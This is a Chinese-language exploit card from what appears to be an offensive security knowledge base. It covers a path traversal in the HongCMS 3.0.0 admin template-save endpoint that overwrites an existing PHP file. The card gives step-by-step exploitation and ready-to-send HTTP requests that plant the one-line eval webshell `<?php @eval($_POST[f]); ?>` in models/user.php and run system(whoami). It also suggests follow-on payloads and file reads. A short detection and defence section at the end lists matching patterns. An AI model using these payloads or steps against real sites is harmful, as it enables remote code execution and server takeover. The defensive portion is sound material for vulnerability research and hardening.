---
id: web-php-rce-hongcms-template-save-file-traversal-overwrite
title: HongCMS 3.0.0 后台模板保存 file 参数路径穿越：is_writable 限制下覆盖已存在 PHP 文件（models/user.php）写一句话 getshell
type: scenario
domain: web
path: web/php/rce
technique: hongcms-template-save-file-traversal-php-overwrite
tags:
- php
- cms
- hongcms
- path-traversal
- arbitrary-file-write
- webshell
- backend
- rce
cve: []
severity: high
confidence: high
status: verified
affected_versions: HongCMS 3.0.0
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1373
  verified_at: '2026-12-18T18:47:29+08:00'
  notes: 已对照原文全文与 7 张截图核对：/admin/index.php/template/save 请求、file=../../../models/user.php&dir=Default%2F&filecontent=<?php @eval($_POST[f]); ?>、ForceStringFrom/ForceString→EscapeSql(trim()) 源码、is_writable 手册说明、models/user.php 原内容（Hello, world go 6661!）、访问 /models/user.php POST f=system(whoami); 回显 win-ip5e0kr7tgj\f1ower、save 响应「操作成功」与 HongCMS(3.0.0) 均与原文/截图一致；原文 install 误拼 /intall 已按 /install 表述。dedup 复查：仅自身 duplicate，top 候选 BlueCMS tpl_name 穿越（cosine 0.903）为不同产品/参数与 PoC，库内按产品一卡，保留非重复。affected_versions 按原文 HongCMS 3.0.0 保留；domain web == path web/php/rce；卡片无来源 URL、无比赛名/题目名。未实测复现。
url: /docs/web/php/rce/web-php-rce-hongcms-template-save-file-traversal-overwrite/
draft: false
kb_aliases:
- HongCMS 任意文件写入
- HongCMS 模板保存 路径穿越
- template/save file 穿越
- HongCMS 3.0.0 远程代码执行
- is_writable 覆写 php getshell
- filecontent 写马
- HongCMS filecontent 一句话
---

## 一句话结论

HongCMS 3.0.0 后台「系统 → 模板管理」的模板保存接口 `/admin/index.php/template/save` 把用户可控的 `file`（以及构造函数的 `dir`）直接拼进 `$filepath = temp_path . current_dir . file`（`ForceStringFrom` 仅做 `EscapeSql(trim())`，不过滤 `../`），配合 POST 的 `filecontent` 原样写入，可穿越模板目录覆写任意**已存在且可写**的文件；因 `is_writable()` 要求目标文件已存在，选择 Web 根下已存在的 PHP 文件（如 `/models/user.php`）传入 `file=../../../models/user.php&dir=Default/` 与 `filecontent=<?php @eval($_POST[f]); ?>` 覆写为 webshell，再 POST 该文件即可执行任意命令。

## 原理

- **入口与参数**：后台模板编辑页（`/admin/index.php/template/edit?dir=Default&file=about.tpl`）保存时 POST 到 `/admin/index.php/template/save`，表单参数 `file=文件名&dir=目录&filecontent=修改后的内容`。`dir` 被 `c_template` 构造函数读入 `$this->current_dir = ForceStringFrom('dir')`，`temp_path = ROOT.'public/templates/'`。
- **路径拼接**：`/admin/controllers/tmplate.php` 的 `save()`：`$file = ForceStringFrom('file'); $filepath = $this->temp_path . $this->current_dir . $file;`。`ForceStringFrom()` 只是从 `$_GET`/`$_POST` 取值后经 `ForceString()`（`EscapeSql(trim())`）转义 SQL 特殊字符，不处理 `..`、`/`。因此 `dir=Default/`、`file=../../../models/user.php` 得 `ROOT/public/templates/Default/../../../models/user.php` → `ROOT/models/user.php`（Default → templates → public → ROOT 共三级 `../`），`$filepath` 完全可控。
- **写内容的约束**：`if (is_writable($filepath))` 先判断目标“存在且可写”，不满足则报 `模板文件(…)不可写! 请将其属性设置为: 777`；满足后 `$filecontent = trim($_POST['filecontent'])`（若有 magic_quotes_gpc 则 stripslashes），`fopen($filepath,'wb')` + `fputs` 原样写入——内容也完全可控。所以攻击者不能新建文件，只能挑一个已存在、Web 进程可写、且能通过 HTTP 访问（或能被 include）的 PHP 文件来覆写。
- **为什么能 RCE**：Web 根下现成的 PHP 文件（如 `models/user.php`，原内容 `<?php if(!defined('ROOT')) die('Access denied.'); class user{ function gogo(){ echo "<br>Hello, world go 6661!"; } }`）平时直接访问会因 `Access denied.` 无输出；把它覆写成 `<?php @eval($_POST[f]); ?>` 后，请求 `/models/user.php` 即先执行 eval，POST `f=system(whoami);` 返回命令回显，等价于后台上传/写入任意 PHP 内容的任意文件写入漏洞。
- **根因**：模板文件保存功能把“模板目录内的相对文件名”当成路径直接拼接，既无 `../` 过滤也无 realpath 前缀校验；`is_writable` 只判断可写性，不约束路径落在模板目录内。

## 触发条件

- 目标为 HongCMS 3.0.0（安装后按提示删除 `/install/` 目录）；
- 攻击者拥有后台管理员账号会话（管理员账号/密码）；
- 后台模板管理功能可用（`/admin/index.php/template/save` 可达）；
- Web 根下存在 Web 进程可写、并可通过 HTTP 访问的 `.php` 文件（如 `models/user.php`、`index.php` 等，权限需可写）。

## 利用步骤

1. 完成安装（`/install/index.php` 图形化安装，按提示删除 install 目录）并登录后台。
2. 进入 系统 → 模板管理 → 模板文件列表，编辑任意模板并抓包：确认保存请求是 `POST /admin/index.php/template/save`，参数 `file`、`dir`、`filecontent`。
3. 选一个已存在可写的 PHP 文件做目标（如 `models/user.php`），构造穿越：`dir=Default/`，`file=../../../models/user.php`。
4. `filecontent` 填一句话 `<?php @eval($_POST[f]); ?>`，发送保存请求（响应出现“操作成功”）。
5. 访问 `http://<target>/models/user.php`，POST `f=system(whoami);`（例如用 Burp Repeater）验证命令执行，返回主机用户名即成功。
6. 后续可将一句话换为其它 payload，或继续 `system`/`cat` 读配置/flag。

## PoC

```http
POST /admin/index.php/template/save HTTP/1.1
Host: <target>
Cookie: <管理员后台 Cookie>
Content-Type: application/x-www-form-urlencoded

file=../../../models/user.php&dir=Default%2F&filecontent=%3C%3Fphp%20%40eval(%24_POST%5Bf%5D)%3B%20%3F%3E
```

```http
POST /models/user.php HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

f=system(whoami);
```

说明：`dir` 可取 `Default/`（默认模板目录，`dir` 几乎只能指向该目录，原文用 URL 编码 `Default%2F`）；`../` 层数按模板目录与站点根的相对位置调整；`filecontent` 原文 payload 为 `<?php @eval($_POST[f]); ?>`，实测返回 `win-ip5e0kr7tgj\f1ower`（Windows 主机）。

## 变体与关联

- 同类 CMS 后台模板保存/编辑路径穿越写 PHP：[[web-php-rce-bluecms-tpl-manage-tpl-name-traversal-write]]（BlueCMS 模板编辑 tpl_name 穿越覆写根目录 php）、[[web-php-rce-cmseasy-cve-2021-42643-template-save-file-write]]（CmsEasy 模板保存 sid 穿越写 shell）、[[web-php-rce-dedecms-backend-template-runphp-eval-webshell]]、[[web-php-rce-eyoucms-backend-template-php-exec-webshell]]、[[web-php-rce-empirecms-admin-template-plan-php-webshell]]、[[web-php-rce-hkcms-template-edit-short-tag-recompile]]。
- 相近的“后台保存接口路径穿越覆写 PHP”：[[web-php-eoffice-lang-trans-save-traversal-php-file-overwrite]]（e-office 语言包保存接口）。
- 变体：`is_writable` 不满足时可先找其它可写 php（`index.php`、缓存/上传目录里可访问的 php），或利用 PclZip/归档等旁路新建文件；`get_magic_quotes_gpc()` 开启时 `stripslashes` 会还原 `\`，payload 无需额外转义。
- 变体：若目录无目标可写 PHP，可考虑 PHP session 文件包含等二次利用，原文仅测了覆写既有文件路线。
- 边界：后台不可达/无管理员凭据、`models/` 等目录只读、PHP 文件被 static/禁止解析时失效。

## 检测与防御

- 防御：模板保存等文件写入接口对 `file`/`dir` 做 `basename` 白名单 + `realpath` 前缀校验，确保最终路径位于模板目录内；禁止 `..` 与绝对路径。
- 防御：Web 目录对 Web 进程尽量只读（只有 uploads/cache 等必要目录可写）；后台强认证、限制来源 IP、记录操作审计。
- 检测：`/admin/index.php/template/save` 请求中 `file`/`filecontent` 含 `../` 或 PHP 代码（`<?php`、`eval`、`$_POST`）；HTTP 日志中 `template/save` 后紧跟对新访问 `.php` 文件的 POST；监控 Web 目录下 PHP 文件的 md5 变化（核心文件完整性校验）。
